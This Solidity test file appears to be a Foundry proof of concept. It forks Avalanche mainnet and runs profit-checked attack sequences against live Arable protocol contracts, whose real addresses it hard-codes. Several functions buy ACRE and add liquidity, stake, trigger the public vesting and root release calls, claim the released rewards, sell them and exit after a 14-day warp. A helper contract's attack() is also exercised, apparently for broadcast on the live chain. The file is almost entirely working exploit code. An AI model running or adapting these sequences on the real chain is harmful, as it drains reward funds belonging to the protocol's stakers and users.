// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {ArableJit} from "./ArableJitCopy.sol";

interface Vm {
    function createSelectFork(string calldata urlOrAlias) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function deal(address who, uint256 newBalance) external;
    function warp(uint256 newTimestamp) external;
    function roll(uint256 newHeight) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IWAVAX is IERC20 { function deposit() external payable; function withdraw(uint256) external; }
interface IUniV2Pair is IERC20 {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
    function mint(address) external returns (uint256);
    function burn(address) external returns (uint256, uint256);
}
interface IVesting {
    function release() external;
    function totalAmount() external view returns (uint256);
    function startAmount() external view returns (uint256);
    function startTime() external view returns (uint256);
    function totalReleased() external view returns (uint256);
    function divider() external view returns (uint256);
    function numerator() external view returns (uint256);
    function paused() external view returns (bool);
}
interface IRoot { function releaseToMember(address) external; function getReleasableAmount(address) external view returns (uint256); }
interface IFarming {
    function deposit(uint256, uint256, bool) external;
    function claim(uint256) external;
    function requestWithdraw(uint256, uint256, bool) external;
    function getTotalDistributableRewards() external view returns (uint256);
    function poolInfo(uint256) external view returns (address, uint256, uint256, uint256);
    function totalAllocPoint() external view returns (uint256);
}
interface ILocker { function lockSize() external view returns (uint256); function releaseLock(uint256) external; }
interface IDStaking {
    function delegate(uint256) external;
    function undelegate(uint256) external;
    function claim() external;
    function claimRewardsFromRoot() external;
    function commissionRate() external view returns (uint256);
    function pendingRewards(address) external view returns (uint256);
    function getDelegatedAmount(address) external view returns (uint256);
}
interface IStakingRoot { function dStakingRewardInfos(uint256) external view returns (address, uint256); }
interface IERC20Meta is IERC20 { function symbol() external view returns (string memory); function name() external view returns (string memory); }

contract ArableFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);
    event log_named_address(string key, address val);

    address constant ACRE = 0x00EE200Df31b869a321B10400Da10b561F3ee60d;
    address constant WAVAX = 0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7;
    address constant PAIR0 = 0x64694FC8dFCA286bF1A15b0903FAC98217dC3AD7;
    address constant PAIR2 = 0xB448A6772648DA6d16Ab0167484242e07AbF644E;
    address constant VESTING = 0xad1cDD8Fd63d21B39967222c9169735A7f5656CB;
    address constant ROOT = 0x842C14962E09FeA54eC9E320a8beE90aD8B32316;
    address constant FARMING = 0x598EBAC38cF211749b1277c9a34d217226A476Af;
    address constant LOCKER = 0x078310e7d6ada2A2dd7EEBee4fB04F4D199a65Fe;
    address constant SR = 0xfBBd365BCb6eC0485036F3223717927d99EEDFAf;
    address constant DS2 = 0x2B49D8320a98f0e44415455e462701c6ed79CBeC;
    address constant AFT = 0xe76a54d67259970A6956ff7ae0Dd79B1B3655cb3;

    function setUp() public {
        string memory rpc = vm.envOr("AVAX_RPC", string("https://avalanche-c-chain.publicnode.com"));
        vm.createSelectFork(rpc);
    }

    function _out(uint256 ain, uint256 rin, uint256 rout) internal pure returns (uint256) {
        if (ain == 0) return 0;
        uint256 a = ain * 997;
        return (a * rout) / (rin * 1000 + a);
    }

    function test_live_state() public {
        emit log_named_uint("block.number", block.number);
        emit log_named_uint("block.timestamp", block.timestamp);
        emit log_named_uint("vesting.paused", IVesting(VESTING).paused() ? 1 : 0);
        emit log_named_uint("vesting.totalReleased", IVesting(VESTING).totalReleased());
        emit log_named_uint("vesting.ACRE.balance", IERC20(ACRE).balanceOf(VESTING));
        emit log_named_uint("root.releasableFarming", IRoot(ROOT).getReleasableAmount(FARMING));
        emit log_named_uint("farming.distributable", IFarming(FARMING).getTotalDistributableRewards());
        emit log_named_uint("farming.ACRE.balance", IERC20(ACRE).balanceOf(FARMING));
        (address lp0, uint256 alloc0,, uint256 lock0) = IFarming(FARMING).poolInfo(0);
        (address lp1, uint256 alloc1,, uint256 lock1) = IFarming(FARMING).poolInfo(1);
        (address lp2, uint256 alloc2,, uint256 lock2) = IFarming(FARMING).poolInfo(2);
        emit log_named_address("pool0.lp", lp0); emit log_named_uint("pool0.alloc", alloc0); emit log_named_uint("pool0.lock", lock0); emit log_named_uint("pool0.lpSupply", IERC20(lp0).balanceOf(FARMING));
        emit log_named_address("pool1.lp", lp1); emit log_named_uint("pool1.alloc", alloc1); emit log_named_uint("pool1.lock", lock1); emit log_named_uint("pool1.lpSupply", IERC20(lp1).balanceOf(FARMING));
        emit log_named_address("pool2.lp", lp2); emit log_named_uint("pool2.alloc", alloc2); emit log_named_uint("pool2.lock", lock2); emit log_named_uint("pool2.lpSupply", IERC20(lp2).balanceOf(FARMING));
        emit log_named_uint("AFT.totalSupply", IERC20(AFT).totalSupply());
        emit log_named_uint("AFT.Farming", IERC20(AFT).balanceOf(FARMING));
        (uint112 r0, uint112 r1,) = IUniV2Pair(PAIR0).getReserves();
        emit log_named_uint("pair0.reserveACRE", uint256(r0));
        emit log_named_uint("pair0.reserveWAVAX", uint256(r1));
        emit log_named_uint("pair0.totalSupply", IERC20(PAIR0).totalSupply());
        (uint112 q0, uint112 q1,) = IUniV2Pair(PAIR2).getReserves();
        emit log_named_uint("pair2.reserveACRE", uint256(q0));
        emit log_named_uint("pair2.reserveUSDT", uint256(q1));
        emit log_named_uint("pair2.totalSupply", IERC20(PAIR2).totalSupply());
        (address dsAddr, uint256 dsRewards) = IStakingRoot(SR).dStakingRewardInfos(2);
        emit log_named_address("dstakingRewards.addr", dsAddr);
        emit log_named_uint("dstakingRewards.amount", dsRewards);
        emit log_named_uint("SR.ACRE.balance", IERC20(ACRE).balanceOf(SR));
        emit log_named_uint("DS2.commissionRate", IDStaking(DS2).commissionRate());
    }

    function test_pool0_attack_live() public {
        emit log_named_uint("attack.block", block.number);
        emit log_named_uint("attack.ts", block.timestamp);
        {
            (uint112 x0, uint112 x1,) = IUniV2Pair(PAIR0).getReserves();
            emit log_named_uint("attack.r0_before", uint256(x0));
            emit log_named_uint("attack.r1_before", uint256(x1));
            emit log_named_uint("attack.pairTS_before", IERC20(PAIR0).totalSupply());
            emit log_named_uint("attack.farmingLP_before", IERC20(PAIR0).balanceOf(FARMING));
        }
        uint256 W = 88 ether; // 88 WAVAX
        uint256 buyBps = 2300;
        vm.deal(address(this), W);
        IWAVAX(WAVAX).deposit{value: W}();
        uint256 initialWavax = IERC20(WAVAX).balanceOf(address(this));
        uint256 gasStart = gasleft();

        uint256 wBuy = (W * buyBps) / 10000;
        (uint112 r0, uint112 r1,) = IUniV2Pair(PAIR0).getReserves();
        uint256 acreOut = _out(wBuy, uint256(r1), uint256(r0));
        emit log_named_uint("attack.wBuy", wBuy);
        emit log_named_uint("attack.acreOut", acreOut);
        IERC20(WAVAX).transfer(PAIR0, wBuy);
        IUniV2Pair(PAIR0).swap(acreOut, 0, address(this), "");

        (r0, r1,) = IUniV2Pair(PAIR0).getReserves();
        uint256 acreBal = IERC20(ACRE).balanceOf(address(this));
        uint256 wAvail = IERC20(WAVAX).balanceOf(address(this));
        uint256 wLiq = (acreBal * uint256(r1)) / uint256(r0);
        if (wLiq > wAvail) wLiq = wAvail;
        uint256 aLiq = (wLiq * uint256(r0)) / uint256(r1);
        if (aLiq > acreBal) aLiq = acreBal;
        IERC20(ACRE).transfer(PAIR0, aLiq);
        IERC20(WAVAX).transfer(PAIR0, wLiq);
        emit log_named_uint("attack.wLiq", wLiq);
        emit log_named_uint("attack.aLiq", aLiq);
        emit log_named_uint("attack.postbuy_r0", uint256(r0));
        emit log_named_uint("attack.postbuy_r1", uint256(r1));
        uint256 lpBefore = IERC20(PAIR0).balanceOf(address(this));
        IUniV2Pair(PAIR0).mint(address(this));
        uint256 lpMinted = IERC20(PAIR0).balanceOf(address(this)) - lpBefore;

        IERC20(PAIR0).approve(FARMING, lpMinted);
        IFarming(FARMING).deposit(0, lpMinted, false);

        IVesting(VESTING).release();
        IRoot(ROOT).releaseToMember(FARMING);

        uint256 acreBeforeClaim = IERC20(ACRE).balanceOf(address(this));
        IFarming(FARMING).claim(0);
        uint256 reward = IERC20(ACRE).balanceOf(address(this)) - acreBeforeClaim;

        uint256 sellAmt = IERC20(ACRE).balanceOf(address(this));
        (r0, r1,) = IUniV2Pair(PAIR0).getReserves();
        uint256 wOut = _out(sellAmt, uint256(r0), uint256(r1));
        IERC20(ACRE).transfer(PAIR0, sellAmt);
        IUniV2Pair(PAIR0).swap(0, wOut, address(this), "");

        uint256 lockId = ILocker(LOCKER).lockSize();
        IFarming(FARMING).requestWithdraw(0, lpMinted, false);
        require(ILocker(LOCKER).lockSize() == lockId + 1, "lock not created");
        uint256 gasUsed = gasStart - gasleft();

        emit log_named_uint("attack.gasUsed", gasUsed);
        emit log_named_uint("lpMinted", lpMinted);
        emit log_named_uint("acreReward", reward);
        emit log_named_uint("wOutRewardSale", wOut);
        emit log_named_uint("lockId", lockId);
        emit log_named_uint("unlockTimestamp", block.timestamp + 14 days);

        vm.warp(block.timestamp + 14 days + 1);
        uint256 gasExitStart = gasleft();
        ILocker(LOCKER).releaseLock(lockId);
        uint256 lpBal = IERC20(PAIR0).balanceOf(address(this));
        IERC20(PAIR0).transfer(PAIR0, lpBal);
        IUniV2Pair(PAIR0).burn(address(this));
        uint256 acreFinal = IERC20(ACRE).balanceOf(address(this));
        (r0, r1,) = IUniV2Pair(PAIR0).getReserves();
        uint256 wOutFinal = _out(acreFinal, uint256(r0), uint256(r1));
        IERC20(ACRE).transfer(PAIR0, acreFinal);
        IUniV2Pair(PAIR0).swap(0, wOutFinal, address(this), "");
        uint256 gasExit = gasExitStart - gasleft();
        uint256 finalWavax = IERC20(WAVAX).balanceOf(address(this));
        emit log_named_uint("exit.gasUsed", gasExit);
        emit log_named_uint("finalWavax", finalWavax);
        emit log_named_uint("profitWavax", finalWavax - initialWavax);
        require(finalWavax > initialWavax, "not profitable");
    }


    function test_combined_pools_live() public {
        address TJ_WAVAX_USDT = 0xeD8CBD9F0cE3C6986b22002F03c6475CEb7a6256;
        uint256 W = 80285169236285410000; // 80.28516923628541 WAVAX
        uint256 x = 30609959498938306000; // 30.609959498938306 WAVAX to buy ACRE
        uint256 u = 4761606221039192000;  // 4.761606221039192 WAVAX -> USDT.e
        emit log_named_uint("comb.block", block.number);
        emit log_named_uint("comb.ts", block.timestamp);
        vm.deal(address(this), W);
        IWAVAX(WAVAX).deposit{value: W}();
        uint256 initialWavax = IERC20(WAVAX).balanceOf(address(this));
        uint256 gasStart = gasleft();

        // 1) buy ACRE on pool0 with x WAVAX
        (uint112 r0, uint112 r1,) = IUniV2Pair(PAIR0).getReserves();
        uint256 acreOut = _out(x, uint256(r1), uint256(r0));
        IERC20(WAVAX).transfer(PAIR0, x);
        IUniV2Pair(PAIR0).swap(acreOut, 0, address(this), "");

        // 2) swap u WAVAX -> USDT.e on TraderJoe WAVAX/USDT.e pair
        (uint112 t0, uint112 t1,) = IUniV2Pair(TJ_WAVAX_USDT).getReserves();
        uint256 usdtOut = _out(u, uint256(t0), uint256(t1));
        IERC20(WAVAX).transfer(TJ_WAVAX_USDT, u);
        IUniV2Pair(TJ_WAVAX_USDT).swap(0, usdtOut, address(this), "");

        // 3) add pool2 liquidity: match usdtOut with ACRE at pool2 ratio
        (uint112 s0, uint112 s1,) = IUniV2Pair(PAIR2).getReserves();
        uint256 dA2 = usdtOut * uint256(s0) / uint256(s1);
        IERC20(ACRE).transfer(PAIR2, dA2);
        IERC20(0xc7198437980c041c805A1EDcbA50c1Ce5db95118).transfer(PAIR2, usdtOut);
        uint256 lp2Before = IERC20(PAIR2).balanceOf(address(this));
        IUniV2Pair(PAIR2).mint(address(this));
        uint256 lp2 = IERC20(PAIR2).balanceOf(address(this)) - lp2Before;

        // 4) add pool0 liquidity with remaining WAVAX and remaining ACRE (ratio limited)
        (r0, r1,) = IUniV2Pair(PAIR0).getReserves();
        uint256 acreRem = IERC20(ACRE).balanceOf(address(this));
        uint256 wRem = IERC20(WAVAX).balanceOf(address(this));
        uint256 needW = acreRem * uint256(r1) / uint256(r0);
        uint256 dA0 = acreRem;
        uint256 dB0 = needW;
        if (needW > wRem) { dB0 = wRem; dA0 = wRem * uint256(r0) / uint256(r1); }
        IERC20(ACRE).transfer(PAIR0, dA0);
        IERC20(WAVAX).transfer(PAIR0, dB0);
        uint256 lp0Before = IERC20(PAIR0).balanceOf(address(this));
        IUniV2Pair(PAIR0).mint(address(this));
        uint256 lp0 = IERC20(PAIR0).balanceOf(address(this)) - lp0Before;

        // 5) stake both LPs and trigger release
        IERC20(PAIR0).approve(FARMING, lp0);
        IFarming(FARMING).deposit(0, lp0, false);
        IERC20(PAIR2).approve(FARMING, lp2);
        IFarming(FARMING).deposit(2, lp2, false);
        IVesting(VESTING).release();
        IRoot(ROOT).releaseToMember(FARMING);

        // 6) claim both pools
        uint256 b0 = IERC20(ACRE).balanceOf(address(this));
        IFarming(FARMING).claim(0);
        IFarming(FARMING).claim(2);
        uint256 rewards = IERC20(ACRE).balanceOf(address(this)) - b0;

        // 7) sell all ACRE into pool0
        uint256 sellAmt = IERC20(ACRE).balanceOf(address(this));
        (r0, r1,) = IUniV2Pair(PAIR0).getReserves();
        uint256 wOut = _out(sellAmt, uint256(r0), uint256(r1));
        IERC20(ACRE).transfer(PAIR0, sellAmt);
        IUniV2Pair(PAIR0).swap(0, wOut, address(this), "");

        // 8) request withdraw both LPs -> 14d locks
        uint256 lockId0 = ILocker(LOCKER).lockSize();
        IFarming(FARMING).requestWithdraw(0, lp0, false);
        uint256 lockId2 = ILocker(LOCKER).lockSize();
        IFarming(FARMING).requestWithdraw(2, lp2, false);
        require(ILocker(LOCKER).lockSize() == lockId2 + 1, "lock2 not created");
        uint256 gasAttack = gasStart - gasleft();
        emit log_named_uint("comb.gasAttack", gasAttack);
        emit log_named_uint("comb.lp0", lp0);
        emit log_named_uint("comb.lp2", lp2);
        emit log_named_uint("comb.rewards", rewards);
        emit log_named_uint("comb.wOutRewardSale", wOut);

        // 9) warp 14d, release locks, burn both, sell all ACRE, convert USDT back
        vm.warp(block.timestamp + 14 days + 1);
        uint256 gasExitStart = gasleft();
        ILocker(LOCKER).releaseLock(lockId0);
        ILocker(LOCKER).releaseLock(lockId2);
        uint256 lp0Bal = IERC20(PAIR0).balanceOf(address(this));
        IERC20(PAIR0).transfer(PAIR0, lp0Bal);
        IUniV2Pair(PAIR0).burn(address(this));
        uint256 lp2Bal = IERC20(PAIR2).balanceOf(address(this));
        IERC20(PAIR2).transfer(PAIR2, lp2Bal);
        IUniV2Pair(PAIR2).burn(address(this));
        uint256 acreFinal = IERC20(ACRE).balanceOf(address(this));
        (r0, r1,) = IUniV2Pair(PAIR0).getReserves();
        uint256 wOut2 = _out(acreFinal, uint256(r0), uint256(r1));
        IERC20(ACRE).transfer(PAIR0, acreFinal);
        IUniV2Pair(PAIR0).swap(0, wOut2, address(this), "");
        uint256 usdtBal = IERC20(0xc7198437980c041c805A1EDcbA50c1Ce5db95118).balanceOf(address(this));
        (t0, t1,) = IUniV2Pair(TJ_WAVAX_USDT).getReserves();
        uint256 wOutUsdt = _out(usdtBal, uint256(t1), uint256(t0));
        IERC20(0xc7198437980c041c805A1EDcbA50c1Ce5db95118).transfer(TJ_WAVAX_USDT, usdtBal);
        IUniV2Pair(TJ_WAVAX_USDT).swap(wOutUsdt, 0, address(this), "");
        uint256 gasExit = gasExitStart - gasleft();
        uint256 finalWavax = IERC20(WAVAX).balanceOf(address(this));
        emit log_named_uint("comb.gasExit", gasExit);
        emit log_named_uint("comb.wOut2", wOut2);
        emit log_named_uint("comb.wOutUsdt", wOutUsdt);
        emit log_named_uint("comb.finalWavax", finalWavax);
        emit log_named_uint("comb.profitWavax", finalWavax - initialWavax);
        require(finalWavax > initialWavax, "combined not profitable");
    }


    function test_broadcast_helper_live() public {
        uint256 W = 80507823748442030080;
        vm.deal(address(this), W);
        IWAVAX(WAVAX).deposit{value: W}();
        uint256 initialWavax = IERC20(WAVAX).balanceOf(address(this));
        ArableJit h = new ArableJit();
        IERC20(WAVAX).approve(address(h), W);
        h.attack(W, 30694852119070019584, 4774811146743015424, 200_000_000 ether, 15_000_000 ether);
        emit log_named_uint("helper.block", block.number);
        emit log_named_uint("helper.attackTs", block.timestamp);
        emit log_named_uint("helper.unlockTime", h.unlockTime());
        uint256 lockedWavax = IERC20(WAVAX).balanceOf(address(this));
        vm.warp(block.timestamp + 14 days + 1);
        h.exit();
        uint256 finalWavax = IERC20(WAVAX).balanceOf(address(this));
        emit log_named_uint("helper.finalWavax", finalWavax);
        emit log_named_uint("helper.profitWavax", finalWavax - initialWavax);
        require(finalWavax > initialWavax, "helper not profitable");
    }

    function test_dstaking_live() public {
        uint256 W = 1 ether;
        vm.deal(address(this), W);
        IWAVAX(WAVAX).deposit{value: W}();
        uint256 initialWavax = IERC20(WAVAX).balanceOf(address(this));
        (uint112 r0, uint112 r1,) = IUniV2Pair(PAIR0).getReserves();
        uint256 acreOut = _out(W, uint256(r1), uint256(r0));
        IERC20(WAVAX).transfer(PAIR0, W);
        IUniV2Pair(PAIR0).swap(acreOut, 0, address(this), "");
        IERC20(ACRE).approve(DS2, acreOut);
        IDStaking(DS2).delegate(acreOut);
        IDStaking(DS2).claimRewardsFromRoot();
        IDStaking(DS2).claim();
        uint256 reward = IERC20(ACRE).balanceOf(address(this));
        uint256 lockId = ILocker(LOCKER).lockSize();
        IDStaking(DS2).undelegate(acreOut);
        vm.warp(block.timestamp + 6);
        ILocker(LOCKER).releaseLock(lockId);
        uint256 acreFinal = IERC20(ACRE).balanceOf(address(this));
        (r0, r1,) = IUniV2Pair(PAIR0).getReserves();
        uint256 wOut = _out(acreFinal, uint256(r0), uint256(r1));
        IERC20(ACRE).transfer(PAIR0, acreFinal);
        IUniV2Pair(PAIR0).swap(0, wOut, address(this), "");
        uint256 finalWavax = IERC20(WAVAX).balanceOf(address(this));
        emit log_named_uint("dstaking.reward", reward);
        emit log_named_uint("dstaking.finalWavax", finalWavax);
        emit log_named_uint("dstaking.profitWavax", finalWavax - initialWavax);
        require(finalWavax > initialWavax, "dstaking not profitable");
    }

    function test_negative_controls() public {
        // AFT cannot be bought on checked Pangolin/TraderJoe factories
        emit log_named_uint("aft.totalSupply", IERC20(AFT).totalSupply());
        emit log_named_uint("aft.Farming", IERC20(AFT).balanceOf(FARMING));
        // no release called yet -> root has only dust and farming distributable 0
        require(IRoot(ROOT).getReleasableAmount(FARMING) == 0, "root already released");
        require(IFarming(FARMING).getTotalDistributableRewards() == 0, "farming pending nonzero");
        require(IERC20(ACRE).balanceOf(ROOT) < 1e6, "root not empty");
    }
}
